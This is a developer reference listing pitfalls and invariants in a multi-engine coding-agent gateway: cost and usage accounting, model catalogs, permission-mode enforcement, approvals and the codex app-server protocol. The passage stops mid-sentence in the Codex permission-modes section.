# Gotchas & invariants

Things that cost someone a debugging session. Each one is load-bearing: the obvious-looking
change is the wrong one. Grouped by where they bite. Architecture lives in
[ARCHITECTURE.md](./ARCHITECTURE.md); this is the list of ways to get it wrong.

## Claude engine (Agent SDK / CLI)

- `cwd` is per-query in the SDK; the runner re-pins it every call. `SessionInfo.id` (server id) is
  not `sdkSessionId` (SDK session id used for `resume`).
- The SDK version floats (`^0.3.x`) and its unions grow; protocol mirrors must stay assignable
  both ways (SDK to protocol for events, protocol to SDK for options). Unmodeled SDK messages pass
  through as `sdk_event`: extend the protocol first-class, don't parse payloads client-side.
- **The runner asks for `thinking: { type: 'adaptive', display: 'summarized' }`.** Without it the
  SDK returns thinking blocks with empty text, and Opus 5.5 (and Fable 5.x) files a few percent of
  its user-facing lines as a second thinking block instead of a text block: a reply to a mid-turn
  message, a "two decisions from you" question. With empty thinking those lines vanish from every
  client and from the CLI's own jsonl; the interactive CLI shows them only because it requests
  summaries (`showThinkingSummaries`). Measured 2026-10-08 over local transcripts: Opus 5 0% of
  ~40k steps, Opus 5.5 3 to 5% since its release, in the SDK and the CLI alike. Haiku 4.5
  accepts the option too. `extraOptions.thinking` still overrides it.
- **Those user-facing lines are found by position, never by wording.** The SDK sends one content
  block per `assistant_message`, all sharing the API `message.id`; a thinking block whose previous
  block in the same id was also thinking is the reader's. `AddressedThinking` (claude engine, live
  and history replay) stamps it `ThinkingBlock.addressed`, `proseText` counts it as prose (unread,
  peer peeks), and every client draws it as a reply that the thinking fold and hide never touch.
  A single block with several paragraphs is reasoning, however it reads. Checked 2026-10-08: 5 of
  5 second-in-pair blocks with text were written to the user. iOS decodes it straight to `.text`.
- `total_cost_usd`/`num_turns` on result messages are cumulative **for the engine process**, not for
  the session: roll up last-seen within one process, never sum. `usage` is per-turn: sum
  input+output+cache_creation+cache_read.
- **A session outlives its engine process**, through a dormant wake, a rebuild after a park, and a
  mid-session context clear. `CostLedger` (`core/src/lib/cost-ledger.ts`) is what keeps the session
  total whole: `observeCumulative` for an engine that reports a running total (claude),
  `observeDelta` for one that does not (codex, provider), `rollover()` at a `conversation_reset`,
  and `carryCost()` at rebuild from the `costState()` the park record saved. The context meter rides
  the same seam: a dormant or live record saves `contextState()` (the last full `context_usage`, also
  re-saved when a reading lands after the turn went idle) and the rebuild's `carryContext()` seeds the
  fresh log with it as an event that is not activity, so every client shows the meter before the
  first turn. A cut never carries it.
- **A rebuilt claude process does not reliably count from zero, so its carry is reconciled, not
  added.** The CLI writes a `cost-state` line into its own transcript and restores `totalCostUSD` and
  `modelUsage` from it on a resume or a fork, so the woken process's first result already carries the
  earlier turns. But a transcript written by a CLI predating that feature has no such line, and then
  it does start at zero, and nothing the SDK emits says which happened. So `carryUnlessRestored` holds
  the restorable share pending and decides **once**, at the first non-empty cumulative reading: a
  restored total is the baseline plus new spend, hence at least the baseline on every model and every
  token field at once, and a reading that clears that bar is taken to already contain it. Adding
  unconditionally, which is the obvious implementation, **doubles the total in the common case**.
  Codex and provider report deltas and stay purely additive. A `/clear` is the one boundary that is
  certain: the CLI zeroes the ledger and scopes it to a new conversation id, so `rollover()` folds
  deterministically and pre-clear spend is never restorable.
- **`SessionInfo.totalCostUsd` and `SessionInfo.costUsd` are different claims.** `totalCostUsd` is
  what the engine reported and only claude reports one; `costUsd` is our own figure, priced from
  `usageByModel` through `protocol/src/pricing.ts`. Display surfaces read `costUsd ?? totalCostUsd`.
  An unpriced model yields `undefined`, never `0`: `$0.00` means free, `-` means unknown, and a
  table with no row for the model you actually use understates by an order of magnitude while
  looking fine, which is what `unpricedShare` exists to surface.
- `turn_result.usageByModel` and `turn_result.costUsd` are **session-cumulative for every engine**,
  which is what lets the server's `SpendLedger` bank a per-turn delta by differencing. Its baseline
  comes from `runner.info().usageByModel` at watch time, so a woken session's carried spend is not
  banked a second time.
- On `resume` the SDK re-streams only user messages; the runner backfills full history as
  `replay: true` events and the reducer dedupes doubled user messages by uuid. The SDK never
  echoes streamed-input user messages: the runner emits `user_message` itself in `sendMessage()`.
- Promptless sessions emit no `system_init` until the first message, but the CLI answers control
  requests immediately: the runner fetches capabilities/context eagerly; `useClaudeSession` seeds
  mode/model/status from the `attached` frame's SessionInfo.
- CLI quirks (SDK 0.3.221): `getContextUsage().categories[].color` holds CLI theme token names,
  not CSS; `rate_limit` events can omit `utilization`, render unknown, never 0%.
- **Model list shaping happens once, in `core/src/lib/normalize.ts` (`modelOptionsFromSdk`)**, so
  no client invents its own. `supportedModels()` leads with a `value: 'default'` sentinel that is a
  choice, not a model; it's dropped and its `resolvedModel` forwarded as
  `capabilities.defaultModel`, the session's own live reading (the gateway already pinned an exact model
  at create, below). `displayName` is the family alone or a variant string, so rows are renamed from their
  resolved id. The list is flat; `primary` (newest per family) is derived here since the CLI
  reports no grouping, then re-sorted into `FAMILY_ORDER = ['fable', 'opus', 'sonnet', 'haiku']`
  (unknown family sorts last). A derived name is used only when unambiguous: two rows of one family
  need the CLI's own names to tell apart.
- **Pickers open on `modelMenu` (`protocol/src/model-menu.ts`), never on the raw list.** The
  short list is the default model first (tagged, never a separate "Default" row), then the newest
  model of every other line; "More models" lists everything. A line is the display name with its
  version stripped (`modelLine`: "Opus 4.7" and "Opus 5.5" are `opus`, "GPT-5.6 Terra" is
  `gpt terra`), and catalogs list each line newest first. There is no unset row: every picker
  sends a model. VS Code (`apps/vscode/src/model-pick.ts`) and `ModelSelect` (web, webview) share
  the rule; iOS does not have it yet.
- **Every stored model is an exact id, never a short name and never none** (`server/src/lib/models.ts`
  `modelFor`, on `exactModel` in `protocol/src/model-menu.ts`). The gateway resolves at every write: a
  session's create config, `set_model`, an agent's config (`AgentService` `modelOf`), a saved profile's
  `defaults.model`. `opus` becomes `claude-opus-5-5`, `opus[1m]` keeps its variant, an id no catalog row
  knows passes through (a provider's own name), and none falls back to the profile's `defaults.model`,
  `provider.model`, then the catalog's `defaultModel`. Why: an alias moves to the next release by itself,
  and an unset model left the engine's own config to choose, so two agents asked for "the same" model
  could run different ones and no card could name either. Nothing converts old records on load; stores
  written before this were migrated once by hand (2026-10-29).
- Model availability is mostly a function of the pinned SDK version. Since 0.3.284
  `supportedModels()` also lists the older versions (back to Opus 4.6 and Sonnet 4.6), so
  `core/src/engines/claude/catalog.ts` is its shaped output, whole, with no hand-kept rows; the
  catalog test replays the raw extraction to hold that. Taking a new SDK release is the only way a
  new model reaches us (0.3.293 brought Haiku 5.5 as `haiku`, Haiku 4.5 moved to its dated id,
  and Fable 5.1 to the alias `fable`; 0.3.321 moved `fable` to Fable 5.2). An absent `supportsEffort` with no levels means no effort (0.3.284 reports
  Haiku that way), not the engine default. `pnpm-workspace.yaml` sets `minimumReleaseAge: 0` (confirmed) since pnpm's exclude
  list can't express codex's platform binaries.
- **Two model-list truths coexist; keep both.** The live `capabilities` event is the in-session
  truth for the model switcher (also the only carrier of slash commands and the profile default's
  resolution). The static catalog (`core/src/engines/*/catalog.ts`, served on `ProfileInfo.models`)
  is the create-form truth: it fixes the cold-start free-text picker and may list models the CLI no
  longer reports.
- **A Claude profile's create-form list is the catalog plus what its account adds** (`withAccountModels`,
  `server/src/lib/models.ts`). Some models are gated per account, not per SDK: Mythos 5.1
  (`claude-mythos-5-1`, 0.3.318) is listed by `supportedModels()` only for accounts in the Cyber
  Verification Program. `ProfileModels` (`server/src/services/profile-models.ts`) holds each Claude
  profile's live list, learned from every session's `capabilities` and from `probeModels` (core
  `probeClaudeModels`: a query whose prompt never yields, `supportedModels()`, close; ~0.5 to 4 s, no
  tokens, no MCP servers), run at `listen()`, after a profile save and on an account connect or
  disconnect, forgotten on delete. Each producer is fenced: `forget` bumps the profile's generation, so
  a probe or a session started under the old account never writes, and a write also needs a ticket
  newer than the held one (a session reading beats a slower probe that started first). A runner created
  before the manager (adopted by a hot reload) never teaches: the fresh manager cannot know whether its
  account predates a retarget, so the startup probe fills the list. In memory only: a restart probes again. A catalog row is never dropped because an account lacks it; an added
  row goes ahead of its line so `modelMenu` shows it, and `primary` is recomputed per line. Never
  hard-code a gated model into the catalog: every other account would be offered a model it cannot run. `ProfileInfo.defaultModel` is static too: the profile's `defaults.model`, else
  the catalog's `defaultModel`, exact, from the first request. The live `capabilities.defaultModel`
  stays the session's own reading.
- `supportedModels()` reports per-model reasoning efforts (`supportedEffortLevels`, 0.3.221+),
  forwarded as `ModelOption.reasoningEfforts`; `CreateSessionRequest.reasoningEffort` maps to the
  SDK's `Options.effort`. Effort is an open string end to end (the CLI's vocabulary outruns typed
  unions, e.g. `max`) and the CLI silently downgrades an effort the model lacks, so over-offering
  is safe and under-typing is not.
- **Behind a gateway, a typed `/clear` never reaches the engine; it is a cut.** `routes/ws.ts`
  (`isClearRequest`: the exact `/clear` after trimming, no attachments, or `clear_context`) hands it
  to `ConversationCuts.clearOnIdle`, which starts conversation n+1 under the same id (§ Conversation
  cut). What follows is the engine's own clear, which a standalone runner (no gateway) still runs.
- **A standalone runner's `/clear` is a `conversation_reset`, not a new session.** The CLI parses
  `/clear` itself; the runner maps it to `conversation_reset`; reducers empty `items` while keeping
  session-scoped state. (1) The event log is never truncated, so `SessionRunner.subscribe` skips transcript
  content strictly below the latest reset (protocol's `transcriptContent`, broader than
  `transcriptActivity() > 0`); a superseded reset is skipped with the conversation it cleared.
  (2) `#activityCount` stays monotonic across the reset since it's the unread watermark; a catch-up
  boundary at or past the end of `items` yields no recap row and no dimming, which is what covers
  `/clear`. Clamping the boundary to the item count is the tempting fix and the wrong one: it would
  claim "nothing is new" about a session cleared out from under the reader. (3) The runner adopts
  `new_conversation_id` as `#sdkSessionId` immediately, not at the follow-up `system_init`: a
  dormant record written in between must resume the fresh conversation, not the cleared one.
  Pending approvals survive the reset; `permission_requested`/`permission_resolved` are state, not
  content.
- The CLI pushes `rate_limit_event` only when a window changes, so a watched-not-driven session
  shows no plan usage at all. The runner polls the structured `/usage` control request after init
  and after every turn and re-emits windows as ordinary `rate_limit` events
  (`rateLimitEventsFromUsage`). That control request is marked experimental in the SDK; if it
  disappears, usage goes back to change-only and nothing else breaks.
- **A session's own rate-limit reading can be arbitrarily old; the poll has no timer.** Its
  event-driven call sites (promptless start, `system_init`, `turn_result`) mean an idle session is
  never refreshed by anything it does itself, and replay re-installs the last reading as current.
  `Runner.refreshUsage()` (claude-only, throttled to a minute) runs on every attach, and
  `GET /profiles` asks one live session per profile for a newer reading when the held one is older
  than `USAGE_STALE_MS`. Both are fire-and-forget: never await either. `ProfileUsageTracker`
  (`server/src/services/profile-usage.ts`, confirmed) holds the account-level truth, fed from every
  session's `rate_limit` events, served as `ProfileInfo.usage`. Last-write-wins is by the event's
  own `ts`, never arrival order. The 0%-after-reset inference happens at serve time (confirmed
  `inferredReset: true` in that file), since a fabricated `rate_limit` event would replay from
  transcripts forever; an absent window stays unknown, never 0%. `usageIsStale` (protocol, older
  than `USAGE_STALE_AFTER_MS`, 15 min) is what every surface dims and labels "last reported..." by;
  never hide a stale reading. `mergeUsage` (protocol) prefers the profile's per-window reading
  wherever it exists, not by comparing timestamps.
- **The CLI's own session title is a poll, not an event.** No `SDKMessage` union member carries
  it; it lives on `SDKSessionInfo.summary` / `.customTitle`, returned only by `getSessionInfo` and
  `listSessions`. `SessionRunner` reads it at `system_init` and after each turn
  (`#fetchEngineTitle`). Not read at all while `meta.title` is set (a rename is a person's
  decision); `summary` is taken only when it differs from `firstPrompt` (the SDK falls back to the
  first prompt before a session has a real title).
- **A resumed transcript carries no structure.** `getSessionMessages` returns exactly
  `{ type, uuid, session_id, message, parent_tool_use_id, parent_agent_id, timestamp }`: `isMeta`,
  `isSidechain`, `promptSource`, `origin` are all dropped. The backfill can't mark a harness message
  synthetic from structure the way the live path does: `isSyntheticUserText`
  (`core/src/lib/normalize.ts`) matches the CLI's own wrappers instead (only `<task-notification>` /
  `<local-command-caveat>`). This belongs in the runner, not the reducer: `transcriptActivity`
  counts a non-synthetic user message as a row, so a row the client hides but the count counts is
  an unread badge for work nobody typed.
- **Claude goals (`/goal`) are host commands, and the verdict lives only in the transcript** (CLI 2.1.318,
  `engines/claude/goals.ts`). `setGoal`/`clearGoal` send `/goal <text>` / `/goal clear` as host input: no user row, not
  in `#unanswered` (a slash command is the CLI's once read), matched to the reply by `local_command_run.args`. The
  reply (`Goal set: `, `Goal cleared: `, `No goal set`, or a refusal such as the trusted-workspace or
  `disableAllHooks` text) and its zero-turn `result` (`local_command: 'goal'`) are hidden; the `goal_changed` notice is
  the row. A person's own typed `/goal` keeps its reply and is stamped `human`. A set queues behind a running turn by
  itself; a clear does too and a goal turn can run to its verdict first, so `clearGoal` interrupts a running turn
  first. A met or failed goal is already gone from the engine, so clearing one never talks to it.
- **The stream carries no verdict.** A failed check is a synthetic `Stop hook feedback:\n[<condition>]: <reason>` user
  message; only one naming the goal's exact condition counts (a settings Stop hook reports in the same shape). Met,
  failed and every check are `goal_status` attachments in the transcript, on disk by the `result`: the runner reads the
  last one read-only after each result while a goal is active (tail read, the project dir found by listing, never the
  slug re-derived). `met: true, sentinel: true` is a clear (ours, or the CLI's own after an unrecoverable error).
  Never infer "interrupted" from the result subtype: an interrupt after a check ended `success` with empty text.
- **Resume: the CLI restores the last open goal itself and starts no work for it** (`uNo`: the last `goal_status`
  unless `met` or `failed`). The runner reconciles the record to that and never resends `/goal`. A clear writes
  `met: true, sentinel: true`, so a cleared goal is not restored; for a tombstoned record (`config.goal === null`)
  whose transcript still shows an open goal, the runner puts a hidden `/goal clear` first into the next engine start.
  A record that never saw a goal reads the transcript in the background; one that knows a goal waits for the read.
- `modelProposedGoals: 'disabled'` rides the SDK `settings` (flag source) on every session: `ProposeGoal` is not
  exposed to SDK sessions today, and an approval dialog for it would have no surface here.

## Permissions

- **A turn that ends under a standing approval must be deferred, not discarded.** Session status
  is purely edge-driven (no poll, no reconciliation), so a single dropped edge is permanent for the
  session's life. If the turn-over guard returns early on the turn-over signal and the settle
  follow-up (`#afterApproval`, the claude runner's `after` hook on `RunnerCore`'s approval settle)
  then asserts `running` on the assumption an answered approval means work resumes, a session
  claims to run a turn that already produced its result, for hours, on every client at once (one
  runner field rendered three times). `#turnOverWhileBlocked` (confirmed in
  `core/src/engines/claude/runner.ts`) remembers the fact and the settle path applies it, clearing
  it the moment work genuinely resumes. Tests in `core/test/runner.test.ts` §"status after a turn
  ends under a standing approval" cover both cases. The codex runner applies `idle` ungated at turn
  end instead (harmless there).
- Allowing a permission MUST echo the tool input as `updatedInput` (undefined leads to ZodError,
  tool errors). The fake harness can't catch this class of bug: permission changes need a smoke.
- Switching a live session into `bypassPermissions` needs `allowDangerouslySkipPermissions` at
  spawn, fixed for the session's lifetime, reported as `SessionInfo.canBypassPermissions`: a picker
  disables the mode rather than offering a switch the engine will refuse. Rejected
  `set_permission_mode` returns a `protocol_error` frame.
- `AskUserQuestion` rides `canUseTool`; answers = allow with `updatedInput.answers` (question to
  label(s), comma-joined). `questionBehavior` policy-resolves it unattended ('auto' first option,
  'deny' model decides); under 'ask', job webhooks carry the request for remote answering.
- **`ENGINE_CAPABILITIES` in protocol is the one source of truth for per-engine permission-mode
  restrictions.** `PermissionMode`'s vocabulary is Claude Code's; other engines honor subsets and
  throw otherwise (`protocol_error`). `supportsPermissionMode(engine, mode)` is a lookup into that
  record; a core test pins each adapter's `capabilities` to it by identity. Don't re-encode any
  per-engine list elsewhere.
- **`disableBypassPermissions` is the server-wide mirror of Claude Code's
  `permissions.disableBypassPermissionsMode`, enforced at the gateway.** It refuses
  `permissionMode: 'bypassPermissions'` on session/job creation (403) and strips the
  `allowDangerouslySkipPermissions` pre-authorization from requests rather than refusing outright,
  so clients that ask for the capability by default keep working and only their later switch
  attempt fails. The refusal is only as good as the wire boundary in front of it: `extraOptions`
  is spread into the SDK options *after* the vetted `permissionMode`, so a body key the ladder
  never looked at used to bring bypass back through the side. The projection that closes that is
  in § Server, profiles & auth ("`SessionRunnerConfig` is a host-only superset").
- **A request settled by policy is drawn, never offered.** `resolveByPolicy` (questions under
  `questionBehavior` `auto`/`deny`, the shell read tools) emits `permission_requested` with
  `byPolicy: true` and its `permission_resolved` at once, so the transcript shows what happened.
  Anything that reacts to a request (queue `job_progress`, `SessionNotifier`, the VS Code popup)
  must skip `byPolicy`: the Box once answered such a request, got `false` back from
  `resolvePermission` and cancelled the job.
- **`disableBypassPermissions: 'sessions'` leaves one door open: an operator's job.** Sessions,
  agents, profile defaults and the WS mode switch refuse bypass as with `true`; `POST /jobs` (and
  only it, `vetCreateRequest(.., { job: true })`) lets it through, and non-operators are refused
  anyway (`OPERATOR_ONLY_MODES`). A job's session sits in the registry while it runs and anyone
  who may attach could type into it, so `refuseJobInput` locks it: a WS `user_message` and a peer
  send to a job session still in `bypassPermissions` are refused until the job ends (the job's
  first result closes it). Lowering its mode lifts the lock; raising it back is refused.
  The job's own `context_reset` is not locked: the agent asking is the one already in bypass.
  Every new path that feeds a message into a session must call `refuseJobInput`.
- **`session_writes_lost` is a `session_error`, not an `sdk_event`.** The CLI sends it once, as it
  exits, when ENOSPC/EDQUOT cost transcript lines or `~/.claude.json` changes. `normalizeSdkMessage`
  turns it into a `session_error` notice (`writesLostNotice`), the same channel codex uses for a lost
  or incomplete thread, so every client draws it without a protocol change.
- **`SessionInfo.engineVersion` is the engine's own version, never ours.** Claude: `system/init`'s
  `claude_code_version`. Codex: the version in `initialize`'s `userAgent` (`<client>/<version> ...`),
  read on every connect. Absent until the engine has started (a dormant record has none).

## Provider engine (AI SDK v7)

- v7 inverts two conventions this repo had baked in: `result.usage` is already cumulative across
  steps (summing per-step usage double-counts; `AiSdkRunner` maps it once per turn), and a tool
  without a local `execute` terminates the loop rather than pausing it. Continuation is
  message-state replay (persist `responseMessages`, append a `ToolResultPart`, re-invoke), not
  resuming a suspended loop. Approvals map to v7's separate `toolApproval` mechanism. v7 is
  ESM-only and needs Node >= 22.
- **A reply is spliced in where its request ended.** `sendMessage` appends to the history at once,
  so a message sent while a leg streams sits after that leg's request. `#settleResponse` inserts the
  response at the request's length, never at the end, so the message stays last, unanswered, and
  the queued `#runTurn` sees a user message and runs it. Appending at the end made the history end
  in an assistant message and left the send pending until the next one.
- `AiSdkRunner` streams every leg (`agent.stream`, never `generate`): `stream_delta` per token
  (suppressed by `includePartialMessages: false`), assistant/tool messages flushed per step. Tests
  must mock `doStream`, not `doGenerate`; only `generateDigest` still consumes `doGenerate`.
- A thrown `execute` yields a `tool-error` part absent from `result.toolResults` even though the
  SDK already fed the error back and kept looping. Deriving "which calls parked" from `toolResults`
  parks forever on an already-answered call: `AiSdkRunner` derives settled ids from
  `responseMessages` tool parts instead. Tool results are spliced before user messages typed
  mid-park (providers reject non-adjacent results); `interrupt()` rescues a parked turn by failing
  its calls; a turn whose history already ends with the assistant is skipped.
- Provider engines have no `supportedModels()`: the model picker offers `provider.models` as
  declared, falling back to `provider.model` alone. Don't ship a static model table for this
  engine, it goes stale for openai-compatible endpoints (claude/codex catalogs are the deliberate
  exception, since those model sets are properties of a pinned binary, not an operator's endpoint).
  `SessionInfo.engine`/`capabilities` are reported by each runner itself; no event carries them,
  the attach snapshot is the only source.
- `createEngineRunner` has four obligations invisible in its types, each a runtime-only failure:
  forward `restore` (else a woken session starts empty), adopt `id` (else the rebuild is refused
  and every client's route/watermark is stranded), seed the VFS only when not restoring (else the
  wake overwrites what the parked turn wrote), and dispose per-session resources in `onClose`
  (which also runs on park). `createEngineSession({ seedVfs, id })` covers two of these;
  `createProviderRunner` (server) does all four.
- The `'provider'` engine is the host-assembled escape hatch behind `createEngineRunner`: its core
  adapter is a pseudo-adapter (capabilities, an `apiKeyEnv` presence probe, an empty catalog) whose
  `createRunner` throws; the server routes provider creates to the hook.
- **An approval's `updatedInput` has to reach the model's history, not just the executor.** The
  assistant message already holds the `tool-call` part the model wrote; amending only
  `PendingToolCall.input` runs the edit while history still claims the original, so the next leg
  reasons from arguments never executed. `#amendToolInput` (confirmed in
  `core/src/engines/provider/runner.ts`) rewrites the matching history part too, immutably, inside
  `#dispatchSingle`'s pending guard, so an approval answered after an `interrupt()` already failed
  the call amends nothing. Both halves ride `#buildSnapshot`, so the edit survives park/resume.
- The transcript keeps the input the model wrote, on all three engines: the edit goes to the tool,
  not the row, and `permission_resolved` carries no input. Surfacing an edit in the transcript is a
  cross-engine protocol change, not a runner fix.

## Codex engine (`codex app-server` / the `@openai/codex` binary)

- **One `codex app-server` JSON-RPC child per session**, spawned lazily and held across turns; the
  conversation is a *thread* the binary persists in `CODEX_HOME`. Mid-turn mutability is off
  (`setModel`/`setPermissionMode` throw mid-turn); between turns everything is a `turn/start`
  parameter. We no longer ship the old `codex exec` transport (one child per turn, no partial
  messages, could not stream).
- **Wire framing is NDJSON with a bare envelope**: one JSON object per line, `{id, method, params}`
  / `{id, result|error}`, no `jsonrpc: "2.0"` field, notifications carry `emittedAtMs`. Handshake:
  `initialize` -> `initialized` (client notification) -> `thread/start`/`thread/resume` ->
  `turn/start`. Schema regenerates from the binary: `codex app-server generate-json-schema --out
  <dir>`.
- **The v2 vocabulary is camelCase; snake_case JSONL (OpenAI's exec-era docs) is a different
  protocol.** `agentMessage`/`aggregatedOutput`/`exitCode`/`localImage`, `fileChange.changes[].kind`
  as an object (`{type: 'update', ...}`), reasoning items carrying `summary[]` (default stream) and
  `content[]` (raw CoT, operator-config only) instead of `text`. Don't paste exec-era mappings.
- **Item ids are namespaced per turn**: `<nonce>:<itemId>`, a random per-turn nonce (not a counter,
  which would restart with a respawned process). Both transcript reducers upsert by id. Whether
  app-server item ids are unique per thread is unverified.
- **Streaming is real tokens** (`streaming: 'token'`): `item/agentMessage/delta` and reasoning
  deltas arrive token-by-token; `item/completed` supersedes the stream with final text.
  `smoke:codex` asserts deltas agree with the completed message.
- **A mid-turn message is `turn/steer`, not a queued turn.** `turn/steer {threadId, expectedTurnId,
  input}` takes the same `UserInput` union as `turn/start`; `expectedTurnId` is a precondition the
  server rejects once it no longer names the active turn, and rejection falls back to the queue path
  (message never lost, never duplicated). Detecting an unsupported binary: `runner.ts` treats both a
  literal `-32601` and a `-32600` whose message includes `unknown variant \`turn/steer\`` as "cannot
  steer" (measured against 0.153.4: unknown method is `-32600` via a serde miss on `ClientRequest`,
  not `-32601`). Steering is allowed while an approval is pending, since the approval gates the tool
  call, not the turn's input channel.
- **Approvals require two gates, either alone is not enough**: `initialize` must declare
  `capabilities: {experimentalApi: true}`, and `approvalPolicy` must be the granular object
  (`{granular: {sandbox_approval, rules, mcp_elicitations, request_permissions, skill_approval}}`) -
  the string vocabulary (e.g. plain `'untrusted'`) never asks. The runner declares `experimentalApi`
  unconditionally with no non-experimental fallback; `smoke:codex --canary` pins both gates.
- **A codex command approval is an escalation after a sandbox refusal, not a gate before
  execution.** The command already ran and was blocked; the request's `reason` is codex's own
  sentence, and accepting re-runs the command WITHOUT the sandbox. The runner authors
  `PermissionRequest.title`/`decisionReason` from that reason verbatim, anchored to the
  already-emitted tool card. Five wired channels: `item/commandExecution/requestApproval`,
  `item/fileChange/requestApproval`, `item/permissions/requestApproval` (allow echoes the requested
  profile back, turn-scoped), `item/tool/requestUserInput` (AskUserQuestion convention),
  `mcpServer/elicitation/request` (allow's `updatedInput` becomes the elicitation `content`).
  Anything else gets a JSON-RPC -32601, not a hang. An unanswered approval waits forever unless
  `approvalTimeoutMs` (or gateway-wide `defaultApprovalTimeoutMs`) is set; unset/null/0 all mean
  never. Turn end, interrupt, child death and session close all sweep pending approvals.
- **`request_user_input` needs two spawn-time gates too, and one without the other reads as the
  tool not existing.** `tools.experimental_request_user_input.enabled=true` registers it;
  `features.default_mode_request_user_input=true` lets the router run it outside Plan mode (with
  only the first, a Default-mode call is refused with `request_user_input is unavailable in Default
  mode` and the model answers "the tool is unavailable in the current mode"). Neither has a
  per-thread switch, so both are `-c` arguments in `APP_SERVER_ARGS` (`engines/codex/connect.ts`),
  on every spawn. `--strict-config` is deliberately NOT passed: an unrecognised `-c` key is ignored
  without it, so an older codex that knows neither gate still starts. The receiving half was already
  wired (`item/tool/requestUserInput` -> the `AskUserQuestion` convention, `questionBehavior`
  policy-resolving it unattended).
- **Codex speaks MCP 2026-07-28 only behind `features.mcp_2026_07_28`** (off by default through
  0.167; without it codex opens with a 2025-06-18 `initialize`). Silkweave 7 servers are
  2026-07-28 only, so without the flag a codex session silently loses their tools. It is a third `-c`
  in `APP_SERVER_ARGS`, so every codex home WorkerDeck runs gets it regardless of `config.toml`.
  Fallback if the flag breaks something: `legacy: true` on the affected Silkweave server.
- **`availableDecisions` is per-request, experimental, and gates the accept side only.** The runner
  sends plain `accept` only when offered; an allow the request doesn't offer plain accept for is
  answered with denial, never silently widened into `acceptForSession` or a persistent execpolicy
  amendment. `decline` is sent even when unlisted (the schema declares it unconditionally). `cancel`
  interrupts the whole turn and maps to deny + `interrupt: true`.
- **The spawn env replaces, never merges.** `spawn(..., { env })` gives the child nothing it isn't
  handed, so the runner always passes a complete environment - a delta silently strands
  `HOME`/`PATH` and the auth chain. The profile's `codexHome` pin rides this env (`CODEX_HOME`);
  `buildRunnerConfig` does not pin it the way claude profiles pin `CLAUDE_CONFIG_DIR`.
- **Auth is the `CODEX_HOME` store, full stop.** The app-server surface reads neither
  `CODEX_API_KEY` (honored only by `codex exec`, not shipped) nor `OPENAI_API_KEY`; either set, a
  turn goes out with no credential ("Missing bearer") - confirmed in `adapter.ts`. `codex login` /
  `codex login --with-api-key` persists into `$CODEX_HOME` (file, or under
  `auth_credentials_store_mode` the OS keyring), which makes `codex login status` exit 0. The
  availability probe trusts `login status` alone. The "Not logged in" verdict prints on stderr and
  the success line includes a masked key fragment: surface exit codes and fixed strings only, never
  that output.
- **The keyring store doesn't break the `codexHome` pinning trap, but for a subtler reason**: the
  store (file vs OS keyring) is chosen by config inside the home, not by whether `CODEX_HOME` is
  set, so pinning the default home stays harmless. No analogue of `claudeSessionEnv`'s skip exists.
  Whether a keyring login is scoped per-home or per-user is unverified.
- `@openai/codex` is pinned to an exact minor (`~0.170.0`; pre-1.0, JSON-RPC schema regenerates per
  release). It's an optional peer of core (`>=0.149.0 <0.171.0`: 0.149.0 is the oldest binary the runner
  was verified against and the ceiling admits the `~0.170.0` the CLI ships and core develops
  against; a `~` range there once excluded exactly that version; absent -> profiles report unavailable,
  creates throw the install message) and a real dependency of the CLI. The runner drives the binary
  directly with no SDK in between (`@openai/codex-sdk` is exec-only, no app-server client), resolved
  through the wrapper package to `vendor/<triple>/bin/codex`. Any change to `CodexRunner`'s spawn
  options, handshake, or event mapping needs a `smoke:codex` run.
- **`turn/completed` carries no usage.** Usage rides `thread/tokenUsage/updated`, whose `last` is
  one model request, not the turn: a tool-looping turn updates several times, so per-turn usage is
  the sum of `last` values seen during the turn, remapped to the Anthropic convention: `inputTokens`
  minus the cached share, reasoning tokens folded into output, `totalCostUsd: 0` = unknown. `total`
  is thread-cumulative and unused (its baseline after a resume is unknowable). Asserted in
  `smoke:codex`.
- **Context usage is the opposite half of the same notification; mixing them up is silent.**
  Occupancy is `last.totalTokens` (overwritten, never summed) against
  `tokenUsage.modelContextWindow`, emitted as a `context_usage` event after each turn - a request's
  input already contains the whole conversation, so the newest request is current occupancy. Sizing
  off `total` instead climbs toward 100% on an almost-empty thread. The event fires only when the
  window is present (no window, no reading - never render 0%), and `categories` is always empty
  (codex publishes no breakdown); an empty breakdown is valid, clients must not draw an empty
  "Breakdown" section.
- **The reported window is a pricing policy, not the model's size.** Formula pinned against 0.149.0:
  `reported = min(model_context_window ?? context_window, max_context_window) * 0.95`. Default read
  for `gpt-5.6-terra` is 258400 though its published API limit is 1,050,000 context; the compiled-in
  catalog says `context_window: 272000, max_context_window: 872000`. 272000 is OpenAI's 2x-billing
  boundary, not a capability ceiling; the 5% is a reserve.
  - The meter reports the window codex actually budgeted for the thread (what decides
    auto-compaction), not the model's ceiling.
  - An operator who wants a bigger window sets `model_context_window` in their own
    `~/.codex/config.toml` - a cost/quota decision, so WorkerDeck never writes it (same posture as
    `network_access`). Caveat to carry with the advice: openai/codex #16068 (dup of #16033, reported
    on 0.116/0.117, unverified on 0.149.0) says raising it breaks auto-compaction permanently after
    the first overflow, because `fill_to_context_window()` writes a near-zero delta and the check
    never fires again.
  - **The cap moves between releases** (openai/codex #32806, #30875): a past reading is not evidence
    against today's reading.
  - **"I reached 800k tokens" is the total-vs-last trap.** The TUI's cumulative `total` passes 800k
    without occupancy ever leaving the window, because auto-compaction keeps resetting it. Since
    2026-09-02 compaction is drawn: `contextCompaction` maps to a `context_compacted` event and a
    boundary row (appears when compaction starts, settles when it lands), and the 272K tier is
    explained in-product from `packages/ui/src/lib/context-note.ts` (keep in sync with
    `docs/PACKAGES.md` §`packages/ui`). The occupancy ring itself deliberately carries no compaction
    mark - it answers "how full now," the transcript row answers "what happened."
  - **Never hardcode a window in our catalog to "correct" this** - it would be wrong for any
    operator who set the override.
  - Unverified: whether the reported window can move mid-thread. The occupancy rule (newest
    `last.totalTokens` against the newest window) would handle it if it did.
- **Rate-limit windows are positional on the wire, named here by measured duration.**
  `account/rateLimits/updated` reports `primary`/`secondary` with `windowDurationMins`; the runner
  maps 300 min -> `five_hour`, 10080 min -> `seven_day` (exact matches), anything else ->
  `window_<n>m` (clients print verbatim, no marker). `status` is `'allowed'` by construction;
  codex's `rateLimitReachedType` is the only signal that flips it `'rejected'`. A window with no
  `usedPercent` is unknown, not zero, and dropped. Unlike Claude (which pushes only on change),
  app-server pushes these during a turn, so the runner only listens. `planType` becomes `plan_info`,
  emitted once per change.
- **Permission modes ride two wire axes in lockstep**: the sandbox (`default` -> read-only,
  `acceptEdits` -> workspace-write, `bypassPermissions` -> danger-full-access) decides what needs
